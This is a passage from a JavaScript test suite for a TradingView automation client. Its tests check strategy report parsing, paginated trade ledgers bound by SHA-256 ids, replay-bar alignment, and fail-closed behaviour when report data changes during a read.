      exit: side(1_700_000_060_000, 102, "Long Exit"), profit: 250, profitPercent: 0.0025, cumulativeProfit: 250, quantity: 10 },
    { number: null, direction: "long", status: "open", entry: side(1_700_000_120_000, 102, "Long"),
      exit: null, profit: 25, profitPercent: 0.00025, cumulativeProfit: 275, quantity: 5 },
  ]);
  assert.equal(report.totalTrades, 1, "the summary still counts closed trades only");
  await tv.getStrategyReport({ tradesLimit: 1 });
  const latest = asPlain(await fx.run(cdp.calls.at(-1)));
  assert.deepEqual(latest.trades.map((trade) => [trade.status, trade.exit, trade.quantity]), [["open", null, 5]]);

  // Without the open row (counts match), the last row is a real closed trade.
  fx.report.trades = fx.report.trades.slice(0, 1);
  await tv.getStrategyReport({ tradesLimit: 10 });
  const closedOnly = asPlain(await fx.run(cdp.calls.at(-1)));
  assert.deepEqual(closedOnly.trades.map((trade) => [trade.status, trade.exit?.label]), [["closed", "Long Exit"]]);
  // An empty exit label alone is not the open row when the counts do not say so.
  fx.report.trades = [{ ...fx.report.trades[0], x: { tm: 1_700_000_060_000, p: 102, c: "", tp: "lx" } }];
  const unlabeled = asPlain(await fx.run(cdp.calls.at(-1)));
  assert.deepEqual(unlabeled.trades.map((trade) => [trade.status, trade.exit?.label]), [["closed", ""]]);
  // Nor is an extra row whose exit carries a real label.
  fx.report.performance.all.totalTrades = 0;
  fx.report.trades = [{ ...fx.report.trades[0], x: { tm: 1_700_000_060_000, p: 102, c: "Long Exit", tp: "lx" } }];
  const labeled = asPlain(await fx.run(cdp.calls.at(-1)));
  assert.deepEqual(labeled.trades.map((trade) => [trade.status, trade.exit?.label]), [["closed", "Long Exit"]]);
});

test("getStrategyReport still reads the long-name trade rows of older builds", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const fx = strategyLedgerFixture();
  const asPlain = (value) => JSON.parse(JSON.stringify(value));
  fx.report.performance.all.totalTrades = 1;
  fx.report.trades = [{
    tradeNumber: 2,
    entry: { time: 1_700_000_120_000, price: 102, id: "Short", type: "short" },
    exit: { time: 1_700_000_240_000, price: 103, id: "Short Exit" },
    profit: { value: -125, percentValue: -0.00125 },
    cumulativeProfit: { value: 125 },
    quantity: 5,
  }];
  await tv.getStrategyReport({ tradesLimit: 5 });
  const report = asPlain(await fx.run(cdp.calls.at(-1)));
  assert.deepEqual(report.trades, [{
    number: 2, direction: "short", status: "closed",
    entry: { time: 1_700_000_120_000, timeIso: new Date(1_700_000_120_000).toISOString(), price: 102, label: "Short" },
    exit: { time: 1_700_000_240_000, timeIso: new Date(1_700_000_240_000).toISOString(), price: 103, label: "Short Exit" },
    profit: -125, profitPercent: -0.00125, cumulativeProfit: 125, quantity: 5,
  }]);
});

test("getStrategyTradeLedger paginates all normalized trades behind a stable ledger id", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getStrategyTradeLedger({ offset: -1 }), /offset must be/);
  assert.throws(() => tv.getStrategyTradeLedger({ limit: 0 }), /limit must be/);
  assert.throws(() => tv.getStrategyTradeLedger({ limit: 501 }), /limit must be/);
  assert.throws(
    () => tv.getStrategyTradeLedger({ expectedLedgerId: "sha256:not-a-hash" }),
    /expectedLedgerId must be/,
  );
  assert.equal(cdp.calls.length, 0);

  await tv.getStrategyTradeLedger({ offset: 0, limit: 1 });
  const expr = cdp.calls[0];
  assert.ok(expr.includes("const allTrades = rawTrades.map"), "ledger identity must cover all trades");
  assert.ok(expr.includes("allTrades.slice(offset, offset + limit)"), "only the requested page is returned");
  assert.ok(expr.includes('subtle.digest("SHA-256"'), "pages must be bound by a cryptographic id");
  const identityStart = expr.indexOf("const identity = JSON.stringify({");
  const identityEnd = expr.indexOf("});", identityStart);
  assert.ok(identityStart >= 0 && identityEnd > identityStart);
  assert.ok(!expr.slice(identityStart, identityEnd).includes("studyId"),
    "ephemeral study ids must not make identical reruns hash differently");
  assert.ok(expr.includes("activeStrategy.value()"), "removed-strategy reports must be refused");
  assert.ok(!expr.includes("createStudy") && !expr.includes("removeEntity"), "ledger reads must not touch the chart");

  const report = {
    currency: "USD",
    settings: { dateRange: { backtest: { from: 1_700_000_000_000, to: 1_700_100_000_000 } } },
    performance: {
      initialCapital: 100_000,
      maxStrategyDrawDown: 40,
      maxStrategyDrawDownPercent: 0.0004,
      all: {
        totalTrades: 2,
        netProfit: 125,
        netProfitPercent: 0.00125,
        numberOfWiningTrades: 1,
        numberOfLosingTrades: 1,
        percentProfitable: 0.5,
        profitFactor: 1.2,
        grossProfit: 250,
        grossLoss: -125,
        commissionPaid: 5,
      },
    },
    trades: [
      {
        e: { tm: 1_700_000_000_000, p: 100, c: "Long", tp: "le" },
        x: { tm: 1_700_000_060_000, p: 102, c: "Long Exit", tp: "lx" },
        tp: { v: 250, p: 0.0025 },
        cp: { v: 250, p: 0.0025 },
        q: 10,
        cm: 2.5,
        rn: { v: 300, p: 0.003 },
        dd: { v: 50, p: 0.0005 },
      },
      {
        tradeNumber: 2,
        entry: { time: 1_700_000_120_000, price: 102, id: "Short", type: "short" },
        exit: { time: 1_700_000_240_000, price: 103, id: "Short Exit" },
        profit: { value: -125, percentValue: -0.00125 },
        cumulativeProfit: { value: 125 },
        quantity: 5,
      },
    ],
  };
  const activeChart = {
    symbol: () => "OANDA:EURUSD",
    resolution: () => "60",
    getAllStudies: () => [{ id: "strategy-1", name: "Ledger Strategy" }],
    getStudyById: () => ({
      getInputsInfo: () => [{ id: "in_0", localizedName: "Length" }],
      getInputValues: () => [
        { id: "pineId", value: "USER;12345678abcdef12" },
        { id: "pineVersion", value: "4.0" },
        { id: "text", value: "secret source is excluded" },
        { id: "in_0", value: 14 },
      ],
    }),
  };
  const strategySource = {
    id: () => "strategy-1",
    metaInfo: () => ({ description: "Ledger Strategy" }),
    reportData: () => report,
  };
  activeChart._chartWidget = {
    _lineToolsSynchronizer: {
      _chartModel: {
        activeStrategySource: () => ({ value: () => strategySource }),
      },
    },
  };
  const context = vm.createContext({
    crypto: webcrypto,
    TextEncoder,
    window: {
      TradingViewApi: {
        activeChart: () => activeChart,
      },
    },
  });
  const page = await vm.runInContext(expr, context);
  assert.match(page.ledgerId, /^sha256:[a-f0-9]{64}$/);
  assert.equal(page.availableTrades, 2);
  assert.equal(page.symbol, "OANDA:EURUSD");
  assert.equal(page.timeframe, "60");
  assert.equal(page.pineId, "USER;12345678abcdef12");
  assert.equal(page.pineVersion, "4.0");
  assert.deepEqual(JSON.parse(JSON.stringify(page.inputs)), [{ id: "in_0", name: "Length", value: 14 }]);
  assert.equal(page.countMatchesSummary, true);
  assert.equal(page.offset, 0);
  assert.equal(page.returned, 1);
  assert.equal(page.nextOffset, 1);
  assert.equal(page.complete, false);
  assert.equal(page.trades[0].reportIndex, 0);
  assert.equal(page.trades[0].number, null);
  assert.equal(page.trades[0].direction, "long");
  assert.equal(page.trades[0].durationMilliseconds, 60_000);
  assert.equal(page.trades[0].commission, 2.5);
  assert.equal(page.trades[0].runUp, 300);
  assert.equal(page.trades[0].drawDown, 50);
  assert.deepEqual([...page.unavailableFields], [], "a field is available if any trade exposes it");
  assert.deepEqual([...page.qualityIssues], []);

  await tv.getStrategyTradeLedger({
    offset: 0,
    limit: 1,
    expectedLedgerId: `sha256:${"0".repeat(64)}`,
  });
  await assert.rejects(
    () => vm.runInContext(cdp.calls[1], vm.createContext({
      crypto: webcrypto,
      TextEncoder,
      window: context.window,
    })),
    /strategy report changed between ledger pages/,
  );

  report.performance.all.totalTrades = 1;
  report.performance.openPL = 25;
  report.trades = [
    report.trades[0],
    {
      e: { tm: 1_700_000_120_000, p: 102, c: "Long", tp: "le" },
      x: { tm: 1_700_000_300_000, p: 103, c: "", tp: "lx" },
      tp: { v: 25, p: 0.00025 },
      cp: { v: 275, p: 0.00275 },
      q: 5,
    },
  ];
  await tv.getStrategyTradeLedger({ offset: 0, limit: 500 });
  const withOpenPosition = await vm.runInContext(cdp.calls[2], vm.createContext({
    crypto: webcrypto,
    TextEncoder,
    window: context.window,
  }));
  assert.equal(withOpenPosition.totalTrades, 1, "summary counts only closed trades");
  assert.equal(withOpenPosition.availableTrades, 2, "ledger retains the marked-to-market open row");
  assert.equal(withOpenPosition.countMatchesSummary, true);
  assert.equal(withOpenPosition.trades[1].status, "open");
  assert.equal(withOpenPosition.trades[1].exit, null, "mark-to-market pseudo exit is not a real fill");
  assert.ok(!withOpenPosition.qualityIssues.includes("report_trade_count_mismatch"));

  const state = {
    schema: "pine_report_state_v1", ledgerId: withOpenPosition.ledgerId, studyId: "strategy-1", currency: "USD",
    metrics: {
      netProfit: 125, netProfitPercent: 0.00125, maxDrawdown: 40, maxDrawdownPercent: 0.0004,
      totalTrades: 1, winningTrades: 1, profitFactor: 1.2, percentProfitable: 0.5,
    },
    openProfit: 25, totalProfit: null,
  };
  const reportStateSha256 = "sha256:" + createHash("sha256").update(JSON.stringify(state)).digest("hex");
  await tv.getStrategyTradeLedger({
    identityStudyId: "strategy-1", expectedLedgerId: withOpenPosition.ledgerId,
    expectedReportStateSha256: reportStateSha256,
  });
  const identityExpr = cdp.calls.at(-1);
  const identity = await vm.runInContext(identityExpr, context);
  assert.deepEqual(JSON.parse(JSON.stringify(identity)), {
    ledgerId: withOpenPosition.ledgerId, studyId: "strategy-1",
    pineId: "USER;12345678abcdef12", pineVersion: "4.0", reportStateSha256,
  });
  assert.ok(Buffer.byteLength(JSON.stringify(identity)) < 8192);
  report.performance.all.netProfit = 150;
  assert.equal((await vm.runInContext(cdp.calls[2], context)).ledgerId, withOpenPosition.ledgerId,
    "ordinary pagination keeps its existing identity schema");
  await assert.rejects(vm.runInContext(identityExpr, context), /captured strategy report metrics do not match/);
  report.performance.all.netProfit = 125;
  for (const [object, key, changed] of [
    [report.performance.all, "netProfit", 150],
    [report.performance.all, "profitFactor", 1.4],
    [report.performance, "maxStrategyDrawDown", 41],
    [report.performance, "openPL", 26],
  ]) {
    const before = object[key];
    object[key] = changed;
    await assert.rejects(vm.runInContext(identityExpr, context), /captured strategy report metrics do not match/);
    object[key] = before;
    let hashes = 0;
    await assert.rejects(vm.runInContext(identityExpr, vm.createContext({
      TextEncoder, window: context.window,
      crypto: { subtle: { digest: async (...args) => {
        const digest = await webcrypto.subtle.digest(...args);
        if (++hashes === 2) object[key] = changed;
        return digest;
      } } },
    })), /strategy report metrics changed during Pine identity verification/);
    object[key] = before;
  }
  report.trades[0].q = 11;
  await assert.rejects(vm.runInContext(identityExpr, context), /captured strategy ledger does not match/);
  report.trades[0].q = 10;
  strategySource.id = () => undefined;
  await assert.rejects(vm.runInContext(identityExpr, context), /captured active study id does not match/);
  strategySource.id = () => "strategy-1";
  await assert.rejects(vm.runInContext(identityExpr, vm.createContext({
    TextEncoder, window: context.window,
    crypto: { subtle: { digest: async (...args) => {
      const digest = await webcrypto.subtle.digest(...args);
      report.trades[0].q = 11;
      return digest;
    } } },
  })), /report contents changed during Pine identity verification/);
  report.trades[0].q = 10;
  let versionReads = 0;
  const getStudyById = activeChart.getStudyById;
  activeChart.getStudyById = () => ({
    ...getStudyById(),
    getInputValues: () => getStudyById().getInputValues().map((value) =>
      value.id === "pineVersion" && ++versionReads === 2 ? { ...value, value: "4.1" } : value),
  });
  await assert.rejects(vm.runInContext(identityExpr, context), /active Pine version changed/);
});

// A Strategy Tester page with one closed trade and the marked-to-market open row.
// Every object the page reads is reachable from `fx`, so a test can swap it.
function strategyLedgerFixture() {
  const report = {
    currency: "USD",
    // As on the live app: no Properties in settings and no initial capital here.
    settings: { dateRange: { backtest: { from: 1_700_000_000_000, to: 1_700_100_000_000 } } },
    performance: {
      maxStrategyDrawDown: 40, maxStrategyDrawDownPercent: 0.0004, openPL: 25,
      all: {
        totalTrades: 1, netProfit: 125, netProfitPercent: 0.00125, numberOfWiningTrades: 1, numberOfLosingTrades: 0,
        percentProfitable: 0.5, profitFactor: 1.2, grossProfit: 250, grossLoss: -125, commissionPaid: 5,
      },
    },
    trades: [
      { e: { tm: 1_700_000_000_000, p: 100, c: "Long", tp: "le" }, x: { tm: 1_700_000_060_000, p: 102, c: "Long Exit", tp: "lx" },
        tp: { v: 250, p: 0.0025 }, cp: { v: 250, p: 0.0025 }, q: 10, cm: 2.5 },
      { e: { tm: 1_700_000_120_000, p: 102, c: "Long", tp: "le" }, x: { tm: 1_700_000_300_000, p: 103, c: "", tp: "lx" },
        tp: { v: 25, p: 0.00025 }, cp: { v: 275, p: 0.00275 }, q: 5 },
    ],
  };
  const fx = {
    report,
    symbol: "OANDA:EURUSD",
    inputValues: [
      { id: "pineId", value: "USER;12345678abcdef12" },
      { id: "pineVersion", value: "4.0" },
      { id: "text", value: "secret source is excluded" },
      { id: "in_0", value: 14 },
      // Strategy Properties arrive as the strategy study's own inputs.
      { id: "in_1", value: 0.00005 },
      { id: "in_2", value: 100_000 },
    ],
  };
  const studyApi = {
    getInputsInfo: () => [{ id: "in_0", localizedName: "Length" }, { id: "in_1", localizedName: "Commission Value" },
      { id: "in_2", localizedName: "Initial Capital" }],
    getInputValues: () => fx.inputValues.map((value) => ({ ...value })),
  };
  fx.chart = {
    symbol: () => fx.symbol,
    resolution: () => "60",
    getAllStudies: () => [{ id: "strategy-1", name: "Ledger Strategy" }],
    getStudyById: () => studyApi,
    _chartWidget: { _lineToolsSynchronizer: { _chartModel: { activeStrategySource: () => ({ value: () => fx.source }) } } },
  };
  fx.source = { id: () => "strategy-1", metaInfo: () => ({ description: "Ledger Strategy" }), reportData: () => fx.report };
  fx.api = { activeChart: () => fx.chart };
  // onDigest(n) runs after the n-th SHA-256 the page computes: 1 = ledger, 2 = report state.
  fx.run = (expression, onDigest) => {
    let digests = 0;
    const crypto = onDigest ? { subtle: { digest: async (...args) => {
      const digest = await webcrypto.subtle.digest(...args);
      onDigest(++digests);
      return digest;
    } } } : webcrypto;
    return vm.runInContext(expression, vm.createContext({ crypto, TextEncoder, window: { TradingViewApi: fx.api } }));
  };
  return fx;
}

const sha256Json = (value) => "sha256:" + createHash("sha256").update(JSON.stringify(value)).digest("hex");
const plain = (value) => JSON.parse(JSON.stringify(value));

test("bound Strategy Tester reads reject a same-name study and a pane change mid-read", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const fx = strategyLedgerFixture();
  let index = 0;
  fx.api.activeChartIndex = () => index;
  await tv.getStrategyReport({ chartIndex: 0, expectedStudyId: "strategy-1" });
  await tv.getStrategyTradeLedger({ chartIndex: 0, expectedStudyId: "strategy-1" });
  const [reportExpr, ledgerExpr] = cdp.calls;
  assert.equal((await fx.run(reportExpr)).totalTrades, 1);
  assert.equal((await fx.run(ledgerExpr)).studyId, "strategy-1");
  fx.source.id = () => "another-strategy";
  await assert.rejects(fx.run(reportExpr), /requested chart or study/);
  await assert.rejects(fx.run(ledgerExpr), /requested study/);
  fx.source.id = () => "strategy-1";
  await assert.rejects(fx.run(ledgerExpr, () => { index = 1; }), /changed during the bound read/);
});

test("bound trade ledgers reject in-place changes during hashing", async () => {
  const cdp = fakeCdp({});
  await new TradingView(cdp).getStrategyTradeLedger({ chartIndex: 0, expectedStudyId: "strategy-1" });
  const mutations = [
    [fx => { fx.report.trades[0].q += 1; }, /report contents changed/],
    [fx => { fx.report.performance.all.netProfit += 1; }, /report summary changed/],
    [fx => { fx.inputValues[3].value += 1; }, /strategy inputs changed/],
  ];
  for (const [change, error] of mutations) {
    const fx = strategyLedgerFixture();
    fx.api.activeChartIndex = () => 0;
    await assert.rejects(fx.run(cdp.calls[0], () => change(fx)), error);
  }
});

test("Replay report and ledger adoption require an explicit pane and study and matching end times", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const binding = { chartIndex: 0, expectedStudyId: "strategy-1", requireReplayAlignment: true };
  assert.throws(() => tv.getStrategyReport({ expectedStudyId: binding.expectedStudyId, requireReplayAlignment: true }),
    /requires chart_index and expected_study_id/);
  assert.throws(() => tv.getStrategyTradeLedger({ chartIndex: 0, requireReplayAlignment: true }),
    /requires chart_index and expected_study_id/);
  await tv.getStrategyReport(binding);
  await tv.getStrategyTradeLedger(binding);
  const fx = strategyLedgerFixture();
  fx.api.activeChartIndex = () => 0;
  const range = fx.report.settings.dateRange.backtest;
  const end = range.to;
  let selected = end;
  let cursor = end / 1000;
  let started = true;
  fx.api.replayApi = async () => ({
    getReplaySelectedDate: () => ({ value: () => selected }),
    currentDate: () => cursor,
    isReplayStarted: () => started,
    isReadyToPlay: () => true,
    isAutoplayStarted: () => false,
  });
  const time = new Date(end).toISOString();
  const expected = { chartIndex: 0, studyId: "strategy-1", symbol: "OANDA:EURUSD", resolution: "60",
    selectedTime: time, cursorTime: time, reportEndTime: time };
  for (const expr of cdp.calls) {
    assert.deepEqual(plain((await fx.run(expr)).replayAlignment), expected);
    range.to = end + 1000;
    await assert.rejects(fx.run(expr), /Replay alignment unconfirmed/);
    range.to = null;
    await assert.rejects(fx.run(expr), /report_end=null/);
    range.to = end;
    cursor--;
    await assert.rejects(fx.run(expr), /Replay alignment unconfirmed/);
    cursor = end / 1000 + 0.0004;
    await assert.rejects(fx.run(expr), /cursor=null/);
    cursor = end / 1000;
    started = false;
    await assert.rejects(fx.run(expr), /not loaded and paused/);
    started = true;
    fx.source.id = () => "other";
    await assert.rejects(fx.run(expr), /requested (chart or )?study/);
    fx.source.id = () => "strategy-1";
  }
  await assert.rejects(fx.run(cdp.calls[1], () => {
    selected += 1000;
    cursor++;
    range.to += 1000;
  }), /Replay alignment changed during the bound ledger read/);
});

test("Replay bar diagnosis identifies a native five-minute bar without authorizing adoption", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const binding = { chartIndex: 0, expectedStudyId: "strategy-1" };
  await tv.diagnoseReplayStrategyBar(binding);
  await tv.getStrategyReport({ ...binding, requireReplayAlignment: true });
  await tv.getStrategyTradeLedger({ ...binding, requireReplayAlignment: true });
  const [diagnostic, strictReport, strictLedger] = cdp.calls;
  const fx = strategyLedgerFixture();
  fx.api.activeChartIndex = () => 0;
  const backtest = fx.report.settings.dateRange.backtest;
  const open = backtest.to / 1000;
  const info = { full_name: fx.symbol, timezone: "America/New_York", session: "1700-1700",
    subsession_id: "regular", bar_fillgaps: false };
  let tail = open;
  let prior = open - 300;
  let end = open + 300;
  let current = end - 1;
  let selected = current;
  let loading = false;
  const items = [{ value: [prior, 1, 2, 1, 2] }, { value: [tail, 1, 2, 1, 2] }];
  const series = { symbolInfo: () => info, sessionId: () => "regular", bars: () => ({ _items: items }) };
  fx.chart.resolution = () => "5";
  fx.chart.chartType = () => 1;
  fx.chart.chartModel = () => ({ mainSeries: () => series });
  const study = fx.chart.getStudyById("strategy-1");
  study.isLoading = () => loading;
  fx.chart.barTimeToEndOfPeriod = time => time === prior ? tail : end;
  fx.chart.endOfPeriodToBarTime = () => tail;
  fx.api.replayApi = async () => ({
    getReplaySelectedDate: () => selected, currentDate: () => current,
    isReplayStarted: () => true, isReadyToPlay: () => true,
    isAutoplayStarted: () => false, isJumpToBarModeEnabled: () => false,
  });
  const read = () => fx.run(diagnostic);
  const match = await read();
  assert.equal(match.status, "same_bar");
  assert.equal(match.barOpen, new Date(open * 1000).toISOString());
  assert.equal(match.barEndExclusive, new Date(end * 1000).toISOString());
  assert.equal(match.adoptionAuthorized, false);
  assert.match(match.ledgerId, /^sha256:[0-9a-f]{64}$/);
  assert.match(match.reportStateSha256, /^sha256:[0-9a-f]{64}$/);
  for (const field of ["summary", "trades", "inputs", "reportState"]) assert.equal(Object.hasOwn(match, field), false);
  await assert.rejects(fx.run(strictReport), /Replay alignment unconfirmed/);
  await assert.rejects(fx.run(strictLedger), /Replay alignment unconfirmed/);

  current = selected = end;
  assert.equal((await read()).status, "different_bar");
  prior = tail;
  tail = end;
  end += 300;
  backtest.to = tail * 1000;
  items[1].value[0] = tail;
  items[0].value[0] = prior;
  assert.equal((await read()).status, "same_bar");
  end -= 60;
  assert.equal((await read()).reason, "nonstandard_bar_duration");
  end += 60;
  items[0].value[0] -= 300;
  assert.equal((await read()).reason, "bar_continuity_unconfirmed");
  items[0].value[0] = tail;
  assert.equal((await read()).reason, "bar_continuity_unconfirmed");
  items[0].value[0] = prior;
  items[0].value[4] = null;
  assert.equal((await read()).reason, "bar_continuity_unconfirmed");
  items[0].value[4] = 2;
  info.bar_fillgaps = true;
  assert.equal((await read()).reason, "series_gap_handling_unconfirmed");
  delete info.bar_fillgaps;
  assert.equal((await read()).reason, "series_gap_handling_unconfirmed");
  info.bar_fillgaps = false;
  loading = true;
  assert.equal((await read()).reason, "strategy_report_unsettled");
  loading = false;
  const nativeEnd = fx.chart.barTimeToEndOfPeriod;
  delete fx.chart.barTimeToEndOfPeriod;
  assert.equal((await read()).reason, "bar_boundary_unconfirmed");
  fx.chart.barTimeToEndOfPeriod = nativeEnd;
  backtest.to -= 300_000;
  assert.equal((await read()).reason, "report_end_does_not_match_last_bar");
  backtest.to += 300_000;
  selected--;
  assert.equal((await read()).reason, "replay_cursor_unconfirmed");
  selected++;

  const moveWholeSnapshot = seconds => {
    tail += seconds;
    prior += seconds;
    end += seconds;
    current += seconds;
    selected += seconds;
    items[0].value[0] = prior;
    items[1].value[0] = tail;
    backtest.to = tail * 1000;
  };
  const mutations = [
    [() => { fx.report.performance.all.netProfit += 1; }, () => { fx.report.performance.all.netProfit -= 1; }],
    [() => { fx.report.performance.sharpeRatio = 1; }, () => { delete fx.report.performance.sharpeRatio; }],
    [() => { fx.inputValues[3].value += 1; }, () => { fx.inputValues[3].value -= 1; }],
    [() => { info.subsession_id = "extended"; }, () => { info.subsession_id = "regular"; }],
    [() => { loading = true; }, () => { loading = false; }],
    [() => { items[0].value[4] += 1; }, () => { items[0].value[4] -= 1; }],
    [() => { current = ++selected; }, () => { current = --selected; }],
    [() => { items[1].value[4] += 1; }, () => { items[1].value[4] -= 1; }],
    [() => moveWholeSnapshot(300), () => moveWholeSnapshot(-300)],
  ];
  for (const [change, restore] of mutations) {
    const result = await fx.run(diagnostic, n => { if (n === 2) change(); });
    assert.equal(result.reason, "evidence_changed_during_read");
    assert.equal(result.adoptionAuthorized, false);
    restore();
  }
});

test("Replay status retains its timestamp display when strict report adoption would reject submilliseconds", async () => {
  const cdp = fakeCdp({});
  await new TradingView(cdp).getReplayStatus();
  const fx = strategyLedgerFixture();
  const end = fx.report.settings.dateRange.backtest.to;
  fx.api.activeChartIndex = () => 0;
  fx.api.replayApi = async () => ({
    currentDate: () => end + 0.25, getReplaySelectedDate: () => end,
    replayResolutions: () => ["60"], currentReplayResolution: () => "60", autoReplayResolution: () => "60",
    isReplayAvailable: () => true, isReplayToolbarVisible: () => true, isReplayStarted: () => true,
    isReadyToPlay: () => true, isAutoplayStarted: () => false, isJumpToBarModeEnabled: () => false,
    autoplayDelay: () => 1000,
  });
  const status = await fx.run(cdp.calls[0]);
  assert.equal(status.currentTime, end + 0.25);
  assert.equal(status.currentTimeIso, new Date(end).toISOString());
});

test("report state capture returns the state and hash that a later identity read verifies", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  for (const bad of [{ captureReportState: false }, { captureReportState: true, identityStudyId: "strategy-1" },
    { captureReportState: true, expectedReportStateSha256: "sha256:" + "c".repeat(64) }]) {
    assert.throws(() => tv.getStrategyTradeLedger(bad), /report state capture takes only/);
  }
  assert.equal(cdp.calls.length, 0);
  const fx = strategyLedgerFixture();
  await tv.getStrategyTradeLedger({ captureReportState: true });
  const captureExpr = cdp.calls.at(-1);
  const capture = plain(await fx.run(captureExpr));
  await tv.getStrategyTradeLedger({ offset: 0, limit: 500 });
  const page = await fx.run(cdp.calls.at(-1));
  assert.equal(Object.hasOwn(page, "reportStateSha256"), false, "ordinary pages keep their schema");
  const state = {
    schema: "pine_report_state_v1", ledgerId: page.ledgerId, studyId: "strategy-1", currency: "USD",
    metrics: {
      netProfit: 125, netProfitPercent: 0.00125, maxDrawdown: 40, maxDrawdownPercent: 0.0004,
      totalTrades: 1, winningTrades: 1, profitFactor: 1.2, percentProfitable: 0.5,
    },
    openProfit: 25, totalProfit: null,
  };
  assert.deepEqual(capture, {
    ledgerId: page.ledgerId, studyId: "strategy-1", pineId: "USER;12345678abcdef12", pineVersion: "4.0",
    reportStateSha256: sha256Json(state), reportStateSchema: "pine_report_state_v1", reportState: state,
  });
  assert.equal(sha256Json(capture.reportState), capture.reportStateSha256, "the returned state rehashes to the capture");
  assert.ok(Buffer.byteLength(JSON.stringify(capture)) < 8192);

  await tv.getStrategyTradeLedger({ identityStudyId: capture.studyId, expectedLedgerId: capture.ledgerId,
    expectedReportStateSha256: capture.reportStateSha256 });
  assert.deepEqual(plain(await fx.run(cdp.calls.at(-1))), {
    ledgerId: capture.ledgerId, studyId: "strategy-1", pineId: "USER;12345678abcdef12", pineVersion: "4.0",
    reportStateSha256: capture.reportStateSha256,
  });
  await tv.getStrategyTradeLedger({ captureReportState: true, expectedLedgerId: capture.ledgerId });
  assert.equal((await fx.run(cdp.calls.at(-1))).reportStateSha256, capture.reportStateSha256);
  await tv.getStrategyTradeLedger({ captureReportState: true, expectedLedgerId: "sha256:" + "0".repeat(64) });
  await assert.rejects(fx.run(cdp.calls.at(-1)), /captured strategy ledger does not match/);
  // A changed strategy Property is a changed study input: a new ledger id, so the
  // earlier capture no longer verifies.
  const identityExpr = cdp.calls.findLast((call) => call.includes('const identityStudyId = "strategy-1"'));
  fx.inputValues[4] = { id: "in_1", value: 0.0001 };
  const changed = plain(await fx.run(captureExpr));
  assert.notEqual(changed.ledgerId, capture.ledgerId);
  assert.equal(changed.reportState.metrics.netProfit, capture.reportState.metrics.netProfit);
  await assert.rejects(fx.run(identityExpr), /captured strategy ledger does not match/);
  fx.inputValues[4] = { id: "in_1", value: 0.00005 };
  delete fx.report.currency;
  await assert.rejects(fx.run(captureExpr), /key metrics or currency unconfirmed/);
  fx.report.currency = "USD";
  fx.source.id = () => undefined;
  await assert.rejects(fx.run(captureExpr), /study id is unconfirmed for report state capture/);
});

test("capture and identity reads refuse unconfirmed versions, ids, inputs, counts and metrics", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  await tv.getStrategyTradeLedger({ captureReportState: true });
  const captureExpr = cdp.calls.at(-1);
  const capture = plain(await strategyLedgerFixture().run(captureExpr));
  // An identity read against whatever the fixture now shows: its current ledger
  // id and the captured state rebound to that id, so only the guard can refuse.
  const identityRun = async (fx, stateChanges) => {
    await tv.getStrategyTradeLedger({ offset: 0, limit: 500 });
    const { ledgerId } = await fx.run(cdp.calls.at(-1));
    await tv.getStrategyTradeLedger({ identityStudyId: "strategy-1", expectedLedgerId: ledgerId,
      expectedReportStateSha256: sha256Json({ ...capture.reportState, ledgerId, ...stateChanges }) });
    return fx.run(cdp.calls.at(-1));
  };
  const cases = [
    ["moving last version", (fx) => { fx.inputValues[1] = { id: "pineVersion", value: "last" }; }, {}, /fixed Pine version is unconfirmed/],
    ["foreign Pine id", (fx) => { fx.inputValues[0] = { id: "pineId", value: "PUB;abcdef1234567890" }; }, {}, /fixed Pine version is unconfirmed/],
    ["unsupported input value", (fx) => { fx.inputValues[3] = { id: "in_0", value: { nested: 1 } }; }, {}, /fixed Pine version is unconfirmed/],
    ["trade count mismatch", (fx) => { fx.report.performance.all.totalTrades = 3; },
      { metrics: { ...capture.reportState.metrics, totalTrades: 3 } }, /fixed Pine version is unconfirmed/],
    ["missing metric", (fx) => { delete fx.report.performance.all.profitFactor; }, {}, /key metrics or currency unconfirmed/],
    ["open position without open profit", (fx) => { delete fx.report.performance.openPL; }, {}, /key metrics or currency unconfirmed/],
  ];
  for (const [name, change, stateChanges, reason] of cases) {
    const fx = strategyLedgerFixture();
    change(fx);
    await assert.rejects(fx.run(captureExpr), reason, name + " (capture)");
    await assert.rejects(identityRun(fx, stateChanges), reason, name + " (identity)");
  }
});

test("capture and identity reads fail closed when the chart, report, trades or inputs change mid-read", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  await tv.getStrategyTradeLedger({ captureReportState: true });
  const captureExpr = cdp.calls.at(-1);
  const capture = plain(await strategyLedgerFixture().run(captureExpr));
  await tv.getStrategyTradeLedger({ identityStudyId: capture.studyId, expectedLedgerId: capture.ledgerId,
    expectedReportStateSha256: capture.reportStateSha256 });
  const identityExpr = cdp.calls.at(-1);
  const changes = [
    ["active chart", (fx) => { const chart = fx.chart; fx.api.activeChart = () => ({ ...chart }); }, /active strategy or report changed during/],
    ["active strategy", (fx) => { fx.source = { ...fx.source }; }, /active strategy or report changed during/],
    ["report object", (fx) => { fx.report = { ...fx.report }; }, /active strategy or report changed during/],
    ["symbol", (fx) => { fx.symbol = "OANDA:USDJPY"; }, /active strategy or report changed during/],
    ["trades array", (fx) => { fx.report.trades = fx.report.trades.slice(); }, /report contents changed during/],
    ["input value", (fx) => { fx.inputValues[3] = { id: "in_0", value: 15 }; }, /inputs changed during/],
  ];
  for (const [name, change, reason] of changes) {
    for (const [mode, expression, purpose] of [["capture", captureExpr, /report state capture/],
      ["identity", identityExpr, /Pine identity verification/]]) {
      const fx = strategyLedgerFixture();
      await assert.doesNotReject(fx.run(expression), name + " " + mode + " control");
      await assert.rejects(fx.run(expression, (n) => { if (n === 2) change(fx); }), (error) => {
        assert.match(error.message, reason, name + " " + mode);
        assert.match(error.message, purpose, name + " " + mode);
        return true;
      });
    }
  }
});

test("fixed Pine hashes refuse a source that UTF-8 cannot represent", async () => {
  const cdp = fakeCdp({});
  await new TradingView(cdp).getFixedPineSourceHashes("USER;12345678abcdef12", "4.0");
  const body = JSON.stringify({ scriptIdPart: "USER;12345678abcdef12", version: "4.0", source: "plot(close)\uD800\n" });
  await assert.rejects(fixedPinePage(cdp.calls[0], body), /not representable as UTF-8/);
});

